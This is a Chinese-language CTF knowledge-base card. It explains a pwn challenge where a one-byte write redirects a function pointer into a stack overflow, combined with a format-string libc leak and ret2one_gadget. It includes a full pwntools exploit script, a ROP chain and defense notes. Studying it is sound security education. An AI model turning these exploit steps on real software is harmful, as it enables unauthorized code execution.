---
id: binary-pwn-stack-dead-byte-write-funcptr-lowbyte-to-read-overflow-ret2system
title: 菜单题 dead() 的 mov [rdx], al 单字节写改函数指针低字节重定向到 to_read：read 0x30 进栈缓冲区（ret 距 0x10）溢出差龙 ret2one_gadget
type: scenario
domain: binary
path: binary/pwn/stack
technique: dead-byte-write-funcptr-lowbyte-redirect-to-read-stack-overflow
tags:
- pwn
- amd64
- stack-overflow
- function-pointer
- one-byte-write
- format-string
- ret2libc
- menu
- heap
- ctf
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-19'
updated: '2026-12-19'
verification:
  verified_by: V1386
  verified_at: '2026-12-19T12:50:43+08:00'
  notes: 已对照原文与图片01-09核对：dead()写偏移取表首dword(id:输入32命中+32 congratulations槽)、写入字节为luckynum(0xaf)低字节，已按image07汇编修正卡内操作数角色；shot函数表布局、to_read read(0,buf,0x30)且ret距0x10、%11$lx泄漏__libc_start_main+240、one_gadget偏移与方法二ROP链均与原文exp一致；dedup仅自身命中，其余候选非同链。
url: /docs/binary/pwn/stack/binary-pwn-stack-dead-byte-write-funcptr-lowbyte-to-read-overflow-ret2system/
draft: false
kb_aliases:
- 单字节写改函数指针低字节
- mov [rdx], al 利用
- dead 函数任意字节写
- 函数指针低字节跳到 to_read
- 格式化字符串泄漏加栈溢出 ret2one_gadget
- 双解 ROP 泄 puts one_gadget
---

## 一句话结论

一道菜单堆题（create/show/drop/shot）里，`shot()` 在 mmap 的函数指针表中分发 `init/get_id/dead/congratulations`，其中 `dead()` 在 `scanf("luckynum")` 后执行 `mov [rdx], al`——写地址 = 函数表基址 + 表首 dword（`id:` 输入 32 → 命中 `+32` 的 congratulations 槽）、写入字节 = `luckynum` 低字节（`0xaf`）的一字节写；用它把该槽函数指针的低字节改成 `0xaf`，使后续间接调用跳到 `to_read`，而 `to_read` 在该路径下以栈缓冲区为参数 `read(0, buf, 0x30)`，缓冲区到返回地址仅 0x10 字节，于是 `b'a'*0x10 + p64(one)` 直接溢出返回到 libc one_gadget（0xf02a4，原 exp 变量名写作 system）；libc 基址由 `show()` 的 `printf(weapon)` 格式化字符串泄漏（`%11$lx` 打出 `__libc_start_main+240`）算出。方法二不走格式化字符串，用同一次栈溢出做 ROP 泄 puts 后算 one_gadget（双解）。

## 原理

- **程序结构**：全局 `weapon` 指针。`create()` 先读长度（≤0x200000）再 `malloc` 并 `to_read(weapon, len)` 写入；`show()` 直接 `printf(weapon)`（格式化字符串漏洞）；`drop()` `free(weapon); weapon=0;`（无 UAF）；`shot()` 流程最大。
- **shot() 的 mmap 函数表**：首次进入时 `*start = mmap(0, 0x28, PROT_READ|PROT_WRITE, MAP_PRIVATE|MAP_ANONYMOUS, 0, 0)`，并写 `*(start+8)=init`、`+16=get_id`、`+24=dead`、`+32=congratulations`；再按用户整数 `v3` 走 1/2/3 分支：分别 `init(…,4/6/8)` 并 `get_id(start)`；`v3==3` 时再 `--*(int*)(*start+4)`，调用 `dead(*start, 8)`，返回真则调用 `congratulations()` 并把 `*start` 清零（下次重新 mmap）。
- **dead() 的单字节写（image 07 汇编）**：入口处 `var_10 = *(int*)(arg1+4)`（`mov eax,[rax+4]`）、`var_C = *(int*)arg1`（`mov eax,[rax]`，表首 dword）；若 `var_10 <= 0`：`printf("%d is dead...\n", *(int*)arg1)` → `puts("Give me your luckynum:")` → `scanf("%d", &var_14)`；随后
  `mov eax, [rbp+var_C]; movsxd rdx, eax; rax = arg1; rax += rdx; rdx = rax; mov eax, [rbp+var_14]; mov [rdx], al`，
  即 `*(char *)(arg1 + *(int*)arg1) = (char)luckynum`：偏移取表首 dword `*(int*)arg1`，写入字节是 `luckynum`（`var_14`）的低字节。exp 在 `id:` 输入 32 → 偏移 32、命中 `+32` 的 congratulations 槽，`luckynum:` 输入 `0xaf` 即把该槽函数指针低字节改成 `0xaf`。
- **一字节改函数指针低字节**：表指针条目（init/get_id/dead/congratulations）低字节可被改后指向同页附近的目标地址。文章把 `+32` 槽（congratulations）的低字节改成 `0xaf`（原话『先转跳到地址低位为 af 的上面，就是上面说的 to_read 函数』），后续对表中该槽的间接调用即进入 `to_read`。
- **to_read 的栈溢出**：`to_read(buf, n)` 内部 `read(0, buf, n)`（image 09：`<to_read+35> call read@plt`，buf=0x7ffc92077ec0，nbytes=0x30）。在 shot 路径下它被以「栈上缓冲区 + 0x30」调用，动态调试可见缓冲区到返回地址只有 `0x10` 字节 → 发送 `b'a'*0x10 + p64(one)` 即控返回地址为 libc one_gadget（0xf02a4，需满足其 `[rsp+0x50]==NULL` 类约束；原 exp 把该变量命名成 system）。
- **libc 泄漏（方法一）**：`weapon` 是 `create()` malloc 的堆块，`show()` 直接 `printf(weapon)`。格式串在堆上（不在栈上），故 `%n` 类写操作难做（拿不到指向目标的栈参数槽），但**泄漏很容易**：weapon 写 `0x0x%11$lx`，`show()` 时 `%11$lx` 打印第 11 个参数——栈上保存的 `__libc_start_main` 返回地址（image 08 栈 dump 中 `0x7fffffffdcf8: 0x00007ffff7a2d830` = `__libc_start_main+240`）；`libc = leak - symbol(__libc_start_main) - 240`；再算 libc-2.23 的 one_gadget：`one = 0xf02a4 + libc`（原 exp 变量名写作 system，但 0xf02a4 是 libc-2.23 的 one_gadget 偏移；文章用本机 Ubuntu 的 libc-2.23，本地与远程一致）。
- **方法二（不用格式化字符串）**：同样用一字节写把调用重定向到 `to_read` 触发栈溢出，但直接用 ROP 链：先 `puts@plt`(0x400740) 打出一个 libc 地址，`one_gadget = 0x45216 + puts - 0x6f690`（libc-2.23 的 puts 偏移 0x6f690，0x45216 为另一 one_gadget），再发送 `p64(one_gadget)` 完成二次覆写。
- **为什么是「两解」**：格式化字符串在本程序里「易泄难写」（heap 格式串），所以它的价值主要是泄漏；真正改控制流的是 dead() 的单字节写 + to_read 栈溢出。两种解法最终都是 ret 到 libc one_gadget（方法一用泄漏的 libc 直接算，方法二用 puts 泄漏现算）。AWD 攻防场景下格式化字符串比单字节写更好 patch（文章建议）。

## 触发条件

- 64 位菜单程序：存在把用户输入当格式串的 `printf(buf)`（buf 在堆/BSS），且能读到栈上的 libc 返回地址（`%N$lx` 偏移需调试确定）。
- 存在偏移/值部分可控的单字节写（本例 dead() 的 `mov [rdx], al`：写地址 = 函数表基址 + 表首 dword，写入值 = 用户输入低字节），能触及到目标函数指针的低字节；目标函数（to_read）与当前指针目标处于同一 256 字节页（仅低字节不同）。
- 被重定向到的函数在该调用路径上把 `read` 读进栈缓冲区且长度大于缓冲区到返回地址的距离（本例 0x30 vs 0x10），无 Canary 或 Canary 未被触发/被处理。
- 目标 libc 版本可知（或方法二先用 puts 泄漏再算）。

## 利用步骤

1. 逆向确认：`show()` 直通 `printf(weapon)`；`shot()` 的 mmap 函数表布局（+8 init、+16 get_id、+24 dead、+32 congratulations）；`dead()` 的字节写偏移取自表首 dword（exp 用 `id:` 输入 32）、写入字节来自 `luckynum`；`to_read` 的 `read(0, buf, n)` 及 `n=0x30`、ret 偏移 0x10。
2. 泄漏（方法一）：`create()` 写入 `0x0x%11$lx`，`show()` 取回 `0x7ffff7a2d830`，`libc = leak - __libc_start_main - 240`，`one = libc + 0xf02a4`。
3. 触发 dead：按各自脚本节奏多次进入 `shot`（对应分支走 init/get_id/扣减计数），进入 `v3==3` 分支的 `dead()`；写偏移为表首 dword（exp 在 `id:` 输入 32 → 命中 `+32` 的 congratulations 槽），在 `luckynum:` 输入 `0xaf` 作为写入字节，把该槽函数指针低字节改成 0xaf。
4. 随后触发被改的间接调用：落到 `to_read`，发送 `b'a'*0x10 + p64(one)`，返回地址被覆写为 one_gadget 拿 shell。
5. 方法二：不创建格式串，直接走第 3 步，第一次溢出发送 ROP 链（writes puts@plt(0x400740) 的参数并回 main/再次 to_read），读回 puts 地址算 `one_gadget = 0x45216 + puts - 0x6f690`，第二次发送 `p64(one_gadget)`。

## PoC

方法一（格式化字符串泄漏 + ret2one_gadget，地址/偏移按目标环境调整）：

```python
from pwn import *
context.arch = 'amd64'
io = remote('<host>', <port>)

def create(data):
    io.sendlineafter(b"exit", b'1')
    io.sendlineafter(b"name:", str(len(data)+1).encode())
    io.sendlineafter(b"name:", data)

def show():
    io.sendlineafter(b"exit", b'2')
    io.recvuntil(b'0x')
    return io.recvline()

io.sendafter(b"name", b'ao')
create(b"0x0x%11$lx")
leak = int(show(), 16)                       # __libc_start_main + 240
libc = leak - 0x20740 - 240                  # e.symbols['__libc_start_main']
one = libc + 0xf02a4                         # libc-2.23 one_gadget（原 exp 变量名写成 system）

# shot 流程控制（按脚本节奏进入 dead）
io.sendlineafter(b"exit", b'4')
io.sendlineafter(b"C++", b'1')
io.sendlineafter(b"id:", b'32')
for _ in range(3):
    io.sendlineafter(b"exit", b'4')
    io.sendlineafter(b'C++', b'4')
io.sendlineafter(b"luckynum:", b'af')        # 0xaf：改函数指针低字节 -> to_read
io.send(b'a'*0x10 + p64(one))                # to_read 栈溢出：ret 距 0x10
io.interactive()
```

方法二（无格式串，ROP 泄 puts + one_gadget）：第一次溢出链 `p64(0x602038+0x40)*2 + p64(0x4010b3) + p64(0x602020) + p64(0x400740) + p64(0x400AAF)`，读回 puts 后 `one = 0x45216 + puts - 0x6f690`，再 `io.send(p64(one))`。

dead() 关键汇编（image 07）：

```asm
call   __isoc99_scanf          ; scanf("%d", &var_14) 读 luckynum
mov    eax, [rbp+var_C]        ; 偏移 = *(int*)arg1（表首 dword）
movsxd rdx, eax
mov    rax, [rbp+var_28]       ; arg1 = 函数表基址
add    rax, rdx
mov    rdx, rax
mov    eax, [rbp+var_14]       ; 写入字节 = luckynum 低字节
mov    [rdx], al               ; *(char*)(base + *(int*)base) = (char)luckynum
```

## 变体与关联

- **仅泄漏的格式化字符串**：heap/BSS 上的格式串无法放目标地址 → 只做 `%N$lx` 泄漏；同类非栈上格式串的「泄漏+写」完整利用见 [[binary-pwn-format-string-nonstack-argslot-freehook-one-gadget]]、[[binary-pwn-format-string-nonstack-pointer-chain-got-overwrite]]。
- **低字节改函数指针**：[[binary-pwn-stack-pie-strncpy-offbyone-function-pointer-lowbyte]]（strncpy 越界 1 字节改栈上函数指针低字节）、[[binary-pwn-stack-controlled-offset-history-write-pointer-lowbyte-leak-redirect]]（可控偏移历史写改指针低字节并跳含栈溢出函数）；本卡是独立 dead() 原语提供的任意偏移单字节写。
- **方法二等价于普通 ret2libc**：栈溢出 → 泄 puts → 算 libc → one_gadget，见同目录 stack ret2libc 系卡。
- **边界**：to_read 与目标函数指针不在同一 256 字节页则不成立；有 Canary 且溢出覆盖到 canary 则需先泄漏；dead 的写偏移取自表首 dword（需先经 `id:` 输入把偏移设到目标槽，如 32），写入字节才由 `luckynum` 决定，且进入 scanf 分支需表 `+4` 计数 ≤ 0；NX 开启时依赖 ret2libc 而非 shellcode。

## 检测与防御

- **防御**：`printf(buf)` 改 `printf("%s", buf)`；函数表项放只读段/校验下标；输入整数做范围校验并限制写偏移；`to_read` 用 `fgets`/限定读长并保证不越过栈缓冲区；编译加 Canary、PIE。
- **检测/审计**：源码/二进制里搜 `mov [reg+reg], al` 形态的字节写与 scanf 紧邻；关注 `mmap(RW)` 上放函数指针表的模式；菜单题的 `id`/`luckynum` 类整数输入是否被当作表偏移/写入字节。
- **样本/日志**：双解的特征串（`%11$lx`、`luckynum` 输入 `0xaf`、`'a'*0x10+p64`）可用于 CTF 流量识别与题目回归验证。
